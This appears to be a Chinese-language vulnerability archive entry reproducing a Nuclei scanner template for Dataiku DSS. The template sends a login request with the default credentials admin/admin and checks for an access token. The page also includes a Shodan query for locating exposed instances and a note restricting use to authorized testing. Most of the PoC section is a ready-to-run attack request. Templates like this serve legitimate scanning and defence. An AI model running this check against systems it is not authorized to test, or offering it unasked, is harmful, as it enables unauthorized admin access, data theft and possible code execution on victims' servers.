---
title: 'dataiku-default-login: Dataiku - Default Login'
cve: ''
severity: 高危
type: ''
vendor: dataiku
product: Dataiku
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/dataiku/dataiku-default-login.yaml
biupoc_url: https://poc.biu.life/ti/B72MDhdapK4rQ7M5c-OOFisCj5gBS20tfG2N-FZQi4nB1r1rKahNcBufCqRPkFRQHQs4R7gvgHsf0yk
references:
- https://github.com/projectdiscovery/nuclei-templates/issues/5674
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/dataiku/dataiku-default-login.yaml
- https://doc.dataiku.com/dss/latest/troubleshooting/problems/cannot-login.html
- https://community.dataiku.com/discussion/1189/how-do-i-change-the-default-password-in-the-community-edition
- https://doc.dataiku.com/dss/latest/security/authentication/index.html
---

# dataiku-default-login: Dataiku - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/B72MDhdapK4rQ7M5c-OOFisCj5gBS20tfG2N-FZQi4nB1r1rKahNcBufCqRPkFRQHQs4R7gvgHsf0yk) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Dataiku
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Dataiku contains a default login vulnerability. An attacker can obtain access to user accounts and access sensitive information, modify data, and/or execute unauthorized operations. This vulnerability may also lead to server-side request forgery and/or remote code execution.shodan: title:"dataiku"

## PoC

```yaml
id: dataiku-default-login

info:
  name: Dataiku - Default Login
  author: random-robbie
  severity: high
  description: Dataiku contains a default login vulnerability. An attacker can obtain access to user accounts and access sensitive information, modify data, and/or execute unauthorized operations. This vulnerability may also lead to server-side request forgery and/or remote code execution.
  reference:
    - https://www.dataiku.com
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:L
    cvss-score: 8.3
    cwe-id: CWE-522
    cpe: cpe:2.3:a:dataiku:data_science_studio:*:*:*:*:*:*:*:*
  metadata:
    verified: true
    max-request: 1
    shodan-query: title:"dataiku"
    product: data_science_studio
    vendor: dataiku
  tags: default-login,dataiku,vuln

http:
  - raw:
      - |
        POST /dip/api/login HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded;charset=utf-8

        login=admin&password=admin

    matchers-condition: and
    matchers:
      - type: word
        part: header
        words:
          - 'dss_access_token'

      - type: status
        status:
          - 200
# digest: 4a0a00473045022100c77d1acc6c0cbd5a887ebab4c4521eb6e202bb6f1412d6cfa49a1d8c4b8b2d62022041a78c75f1fa78cd24a6722fc3ac4d2c98f1754139afcfebbe75b1c94c8cc9f8:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_dataiku-default-login-dataiku-default-login.yaml`](../../pocs/2025/2025_dataiku-default-login-dataiku-default-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/dataiku/dataiku-default-login.yaml
- https://github.com/projectdiscovery/nuclei-templates/issues/5674
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/dataiku/dataiku-default-login.yaml
- https://doc.dataiku.com/dss/latest/troubleshooting/problems/cannot-login.html
- https://community.dataiku.com/discussion/1189/how-do-i-change-the-default-password-in-the-community-edition
- https://doc.dataiku.com/dss/latest/security/authentication/index.html
